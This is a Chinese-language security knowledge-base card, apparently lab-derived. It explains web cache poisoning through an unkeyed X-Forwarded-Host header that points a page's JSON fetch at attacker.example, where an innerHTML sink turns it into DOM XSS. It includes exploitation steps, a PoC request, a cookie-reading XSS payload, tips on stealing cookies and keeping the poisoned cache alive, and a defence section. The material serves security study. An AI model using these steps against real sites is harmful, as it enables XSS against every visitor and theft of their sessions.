---
id: web-generic-cache-poisoning-unkeyed-host-dom-json-innerhtml-xss
title: 未键 X-Forwarded-Host 投毒页面 data.host：客户端 fetch 攻击者 JSON（CORS *）经 innerHTML 渲染触发 DOM-XSS 并被缓存
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: cache-poisoning-unkeyed-host-dom-json-innerhtml
tags:
- web
- cache-poisoning
- dom-xss
- unkeyed-header
- x-forwarded-host
- cors
- jsonp-like
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1187
  verified_at: '2026-12-13T20:35:09+08:00'
  notes: '已对照原文全文与12张图核验（实验5）：X-Forwarded-Host 设置 data.host（图09 响应 data.host 被替换）、initGeoLocate fetch //host/resources/json/geolocate.json、div.innerHTML 拼 j.country、恶意 JSON country=<svg onload=alert(document.cookie)> 与 Access-Control-Allow-Origin: * 均与原文一致。与既有未键头/Cookie 卡（直接注入 script src）为 related 非同链；与实验6组合投毒卡为数据源同型但单级/双级不同。未验证点：未在实验环境复跑。'
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-unkeyed-host-dom-json-innerhtml-xss/
draft: false
kb_aliases:
- 缓存投毒 DOM XSS
- X-Forwarded-Host 投毒 JSON
- data.host 缓存投毒
- geolocate.json 投毒
- innerHTML country XSS
---

## 一句话结论

当页面用未进入缓存键的 `X-Forwarded-Host` 头生成内联 JS 中的 `data.host`，再由 `initGeoLocate('//' + data.host + '/resources/json/geolocate.json')` 去 fetch 地区 JSON、并把 `j.country` 直接 `div.innerHTML` 拼进页面时，可以投毒该页面缓存：让所有访客的浏览器都去攻击者服务器取 JSON，攻击者返回 `{"country":"<svg onload=alert(document.cookie)>"}`（响应带 `Access-Control-Allow-Origin: *`），DOM 注入后脚本在目标站点上下文执行，且缓存持续向所有用户投放。

## 原理

- **未键头部决定数据源**：`X-Forwarded-Host` 不在缓存键中（Vary 未覆盖），但被后端写进页面内联 JS 的 `data.host`；页面逻辑据此拼接 JSON 地址：
  ```html
  <script>initGeoLocate('//' + data.host + '/resources/json/geolocate.json');</script>
  ```
- **客户端跨源取数**：`fetch(jsonUrl)` 由受害者浏览器发向 `data.host` 指定的主机——投毒后即攻击者服务器；只要攻击者的 JSON 响应带 `Access-Control-Allow-Origin: *`，跨源读取就成功。
- **DOM 危险汇聚点**：回调中 `div.innerHTML = 'Free shipping to ' + j.country` 把 JSON 中的 `country` 当 HTML 解析，`<svg onload=...>` 等标签直接执行；由于脚本运行在目标站点页面上下文，可读取目标站点 Cookie/DOM。
- **缓存放大**：向目标页面发送一次带恶意 `X-Forwarded-Host` 的请求，响应（含被投毒的 `data.host`）被 CDN/缓存按 URL 存储（`Cache-Control` 允许缓存）；之后所有访客拿到同一份响应，浏览器统一去攻击者服务器取恶意 JSON，XSS 面向全体用户持续生效。
- **与脚本 src 投毒的差异**：既有未键头投毒多把 payload 注入 `<script src=...>` 的域名直接加载 JS；本变体不改脚本地址，而是控制一个 JSON 数据源，再经 DOM 的 `innerHTML` 汇聚点触发，适合后端对 `script src` 有校验但客户端渲染不安全的场景。

## 触发条件

- 页面内联 JS 使用未键请求头（如 `X-Forwarded-Host`）生成 `data.host` 等数据源地址；该头不出现在 Vary/缓存键中。
- 目标页面可被缓存（`Cache-Control` 允许，扩展名/路由/状态码满足缓存条件）。
- 攻击者拥有可访问的 HTTP 服务并能设置 `Access-Control-Allow-Origin: *`；受害者浏览器可访问该服务。
- 客户端把 JSON 字段写入 `innerHTML`（或其他 HTML 解析 sink），无转义/CSP 限制。

## 利用步骤

1. 用 Param Miner 或手工修改请求头，确认 `X-Forwarded-Host` 会改变页面 `data.host`（响应中可见），且响应头表明页面会被缓存。
2. 在攻击者服务器准备 JSON：
   ```json
   {"country":"<svg onload=alert(document.cookie)>"}
   ```
   响应头设置 `Content-Type: application/json` 与 `Access-Control-Allow-Origin: *`。
3. 向目标页面发送带 `X-Forwarded-Host: <攻击者主机>` 的请求，使含恶意 `data.host` 的页面入缓存（可多次发送/等待后端巡检访问）。
4. 诱导受害者访问被缓存页面，浏览器 fetch 攻击者 JSON 并 innerHTML 渲染，脚本执行；把 `<svg onload>` 换成窃取 Cookie、伪造登录框或发起后台请求的 JS。
5. 若缓存 TTL 较短，用 Burp 持续重放投毒请求维持缓存中的恶意版本。

## PoC

```http
GET / HTTP/1.1
Host: target
X-Forwarded-Host: attacker.example
```

响应中被投毒的内联 JS：

```html
<script>
    data = {
        "host": "attacker.example",
        "path": "/"
    }
    initGeoLocate('//' + data.host + '/resources/json/geolocate.json');
</script>
```

攻击者 JSON（`Access-Control-Allow-Origin: *`）：

```json
{"country":"<svg onload=alert(document.cookie)>"}
```

页面 JS 回调将 `country` 写入 `div.innerHTML`，XSS 执行。

## 变体与关联

- 变体：未键头换成 `X-Host`、`X-Forwarded-Server`、`Forwarded` 等任何进入 `data.*`/配置对象的头；JSON 字段换成任何被 innerHTML/outerHTML/dangerouslySetInnerHTML 渲染的值。
- 变体：若 JSON 仅被 `textContent` 使用则无法 XSS，但可投毒数据内容（如伪造运费/地区信息）；
- 关联：[[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]（未键头/Cookie 直接注入 script src 的经典形态）、[[web-generic-cache-poisoning-original-url-backslash-combined-json-lang-xss]]（同一 data.host JSON 数据源的组合投毒变体）、[[web-generic-cache-poisoning-unkeyed-query-parameter-cloaking]]（未键参数的缓存键错位思路）。
- 边界：CDN 把 `X-Forwarded-Host` 纳入缓存键或 Vary 覆盖时失效；页面不可缓存（`no-store`/动态个性化）时需改用其他键控缺陷；攻击者服务被浏览器 CORS/CSP（connect-src）限制时失效。

## 检测与防御

- 检测：缓存键外的请求头（X-Forwarded-Host 等）导致响应内容变化；页面源码 `data.host` 指向外部域；浏览器对第三方 JSON 的跨源请求带 `Origin` 且响应 `Access-Control-Allow-Origin: *`；缓存中出现含外部域名的页面。
- 防御：缓存键覆盖所有影响响应内容的请求头（Vary/Cache-Key），或干脆不信任 Host 类头部生成客户端数据源；客户端对 JSON 字段使用 `textContent`/转义后再插入 DOM；部署 CSP 限制 connect-src/script；对缓存统一清洗不可信输入。
